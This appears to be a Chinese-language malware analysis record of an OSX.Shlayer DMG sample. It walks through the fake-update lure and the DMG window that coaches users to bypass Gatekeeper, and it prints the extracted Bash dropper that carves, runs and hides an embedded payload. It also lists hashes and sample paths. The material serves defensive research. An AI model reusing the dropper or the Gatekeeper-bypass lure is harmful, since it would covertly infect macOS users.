# [sample] macOS OSX.Shlayer 假更新 DMG 引导右键绕过 Gatekeeper 并执行偏移自解压隐藏脚本实样

* **攻击类型**：高危权限诱导 · 假浏览器/播放器更新诱饵分发、定制 DMG 挂载窗口引导右键绕过 Gatekeeper 及 Bash 脚本尾部偏移自解压执行隐藏载荷
* **活跃时间与地区**：2021-04-29 首次捕获收录（MalwareBazaar 样本库，`OSX.Shlayer` 长期占据全球 macOS 恶意检测量榜首并延续至 2024–2026 年同类社工模板） · 全球范围（macOS 桌面端） · 原始 DMG 体积 `360,707` 字节（约 360.7 KB，解包展开 `1,492,992` 字节）
* **涉事软件与样本**：
  * **恶意家族**：`OSX.Shlayer`（MalwareBazaar 标签：`dmg, gatekeeper, macOS, Shlayer`）
  * **原始交付文件名与内部路径痕**：`Shlayer.dmg`；内部应用路径痕迹 `yWnBJLaF/1302[.]app`
  * **签名状态**：无代码签名 / 未公证 DMG 磁盘映像
  * **主载荷 SHA-256**：`70c6f9da05046525605e2066185929c2659e27a3851dc43d8aa69e2692e6154f`
  * **归档包 SHA-256**：`3da32770bb4935c518152f108ba1096091ab7238506b3daa79164b6d42dfa30b`
  * **本地样本总库路径**：`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/macOS/malicious_samples/raw_archives/OSX.Shlayer_70c6f9da0504_70c6f9da05046525605e2066185929c2659e27a3851dc43d8aa69e2692e6154f.zip`、`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/macOS/malicious_samples/payloads/OSX.Shlayer_70c6f9da05046525.dmg`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：假冒浏览器组件 / Flash 更新页投递轻量化 DMG

* **行为序列与强迫交互**：
  1. 受害者在浏览网页时遭遇伪造的浏览器缺失核心组件、系统字体异常或 Flash Player 过期升级弹窗，页面借乱码背景与组件缺失告警制造紧迫感。
  2. 诱使用户点击下载名为更新包或安装器的 `360,707` 字节轻量化磁盘映像 `Shlayer.dmg`。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术】**
> * 网页伪造播放器更新或浏览器缺失必需系统组件/字体提示，声称不安装将导致页面显示异常或无法播放，诱导下载并运行 `OSX.Shlayer` 安装镜像（注：落地网页与外链来源未包含在离线 DMG 文件内，属 `OSX.Shlayer` 家族典型投递入口）。

![阶段 1 实景（本机实拍 · 同行为序列参照）：Chrome 乱码网页背景上弹出「System font required」伪造组件告警，推荐安装字体包并高亮蓝色「Download font」按钮](../../assets/samples/macos/ref_lab_chrome_font_required_lure.png)

#### 阶段 2：利用自定义 DMG 背景图教唆右键点击绕过 Gatekeeper

* **行为序列与强迫交互**：
  1. 受害者挂载并直接双击 DMG 内的未签名/未公证伪更新应用时，macOS Gatekeeper 弹出「Not Opened」系统安全阻断提示，警告 Apple 无法验证该应用不含恶意软件。
  2. 挂载后的 Finder DMG 窗口内置了自定义背景图（静态解析证实 `has_bg_image = true`），按照 `Shlayer` 经典范式绘制箭头与操作图示，一步步引导受害者取消阻断后改用「右键点击应用 → 打开」，或前往「系统设置 → 隐私与安全性」点击「仍要打开（Open Anyway）」人工拆解侧载防线。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术】**
> * DMG 挂载窗口通过自定义背景图指示用户「右键点击并选择打开」，引导绕过苹果首次运行安全拦截警告（注：背景图内文字未做 OCR 静态提取，交互指引依据 `has_bg_image = true` 实测与 `OSX.Shlayer` 家族标准界面特征还原）。

![阶段 2 系统拦截实景（本机实拍 · 官方系统拦截态参照）：macOS Gatekeeper 阻断未公证应用的默认安全弹窗（「"Example App" Not Opened」），提示 Apple 无法验证其不含恶意软件并提供 Done 与 Move to Trash 按钮](../../assets/samples/macos/ref_official_apple_not_opened_alert.png)

![阶段 2 放行引导实景（本机实拍 · 官方系统设置面板参照）：macOS「隐私与安全性（Privacy & Security）」设置面板，显示应用被阻止提示及「Open Anyway（仍要打开）」放行按钮](../../assets/samples/macos/ref_official_apple_privacy_security_pane.png)

#### 阶段 3：Bash 包装脚本从自身尾部偏移自解压内嵌载荷并后台执行

* **行为序列与强迫交互**：
  1. 受害者人工放行打开隐藏应用后，挂载窗口内无后续安装向导界面，后台直接触发内嵌的纯文本 Bash 包装脚本执行。
  2. 脚本先调用 `mktemp -t Installer` 在临时目录创建随机可执行路径，随后执行 `tail -c 58853 $0 | funzip -1uD9jgw > ${TEMP_NAME}`，从脚本自身文件末尾偏移 `58,853` 字节处直接切割出内嵌的加密/压缩 ZIP 数据并解压写入临时文件。
  3. 脚本赋予临时文件执行权限（`chmod +x`），再通过 `nohup` 将其拉入后台静默运行且把标准输出与错误重定向至 `/dev/null`。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（脚本静默执行，无用户交互界面）。

#### 阶段 4：`killall Terminal` 擦除终端痕迹与后续二阶段执行

* **行为序列与强迫交互**：
  1. 后台拉起二阶段载荷后，脚本末尾立即执行 `killall Terminal` 并 `exit`，强行关闭可能一闪而过的终端窗口以消除执行痕迹、避免受害者察觉异常。
  2. 根据 `OSX.Shlayer` 家族已知行为，自解压释放出的内层载荷随后负责落地广告软件、恶意浏览器扩展或进一步投放窃密模块。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **DMG 磁盘映像解包实证**：
  * 原始样本 `Shlayer.dmg` 大小为 `360,707` 字节，无代码签名与 Apple 公证；内含 zlib 流头（魔数 `78da636018054318`），完整解包后展开体积为 `1,492,992` 字节，存在自定义背景图（`has_bg_image = true`），包含应用路径痕迹 `yWnBJLaF/1302[.]app`。
* **核心自解压 Bash 包装脚本（明文提取原件）**：
  ```bash
  TEMP_NAME="$(mktemp -t Installer)"
  tail -c 58853 $0 | funzip -1uD9jgw > ${TEMP_NAME}
  chmod +x "${TEMP_NAME}" && nohup "${TEMP_NAME}" > /dev/null 2>&1 &
  killall Terminal
  exit
  ```
  * **核心对抗手法**：不同于早期从外部加密 URL 拉取载荷的变种，该实样解包结果 `urls = []`、`certs = []`、`macho_count = 0`，而是采用「脚本末尾附加二进制载荷 + `tail -c 58853 $0 | funzip` 自解压」技术（脚本尾部残留 `PK` `0x03 0x04` ZIP 文件头），既规避了首阶段静态特征扫描与联网行为，又通过 `killall Terminal` 清除交互终端现场。
* **静态分析边界说明**：
  * DMG 解包状态、`has_bg_image = true` 及上述 Bash 自解压清场脚本均来自本地样本字节实证；被 `tail -c 58853` 截取的 58,853 字节内嵌 ZIP 载荷在本次离线解包中未作二次展开释放，故内层最终载荷功能及外部伪造更新落地页均依据 `OSX.Shlayer` 家族公开情报对照说明。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：本篇为本地归档恶意实样深度静态逆向分析档案（源头交叉核验自 MalwareBazaar 情报记录），无独立外部网页报告。
* **真实下载样本**：
  * **主载荷 SHA-256**：`70c6f9da05046525605e2066185929c2659e27a3851dc43d8aa69e2692e6154f`
  * **归档包 SHA-256**：`3da32770bb4935c518152f108ba1096091ab7238506b3daa79164b6d42dfa30b`（来源池：`MalwareBazaar_MacLocal`）
  * **样本总库路径**：
    * `样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/macOS/malicious_samples/raw_archives/OSX.Shlayer_70c6f9da0504_70c6f9da05046525605e2066185929c2659e27a3851dc43d8aa69e2692e6154f.zip`
    * `样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/macOS/malicious_samples/payloads/OSX.Shlayer_70c6f9da05046525.dmg`
  * **本地解包与原始归档路径**：
    * [70c6f9da05046525605e2066185929c2659e27a3851dc43d8aa69e2692e6154f.dmg](file:///c:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/70c6f9da05046525/70c6f9da05046525605e2066185929c2659e27a3851dc43d8aa69e2692e6154f.dmg)（`c:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\70c6f9da05046525\70c6f9da05046525605e2066185929c2659e27a3851dc43d8aa69e2692e6154f.dmg`）
    * [70c6f9da05046525605e2066185929c2659e27a3851dc43d8aa69e2692e6154f.zip](file:///c:/my_huawei/端安全检测智能体/无障碍权限诱导攻击/datasets/mac/malware/malwarebazaar/70c6f9da05046525605e2066185929c2659e27a3851dc43d8aa69e2692e6154f.zip)（`c:\my_huawei\端安全检测智能体\无障碍权限诱导攻击\datasets\mac\malware\malwarebazaar\70c6f9da05046525605e2066185929c2659e27a3851dc43d8aa69e2692e6154f.zip`，解压密码 `infected`）
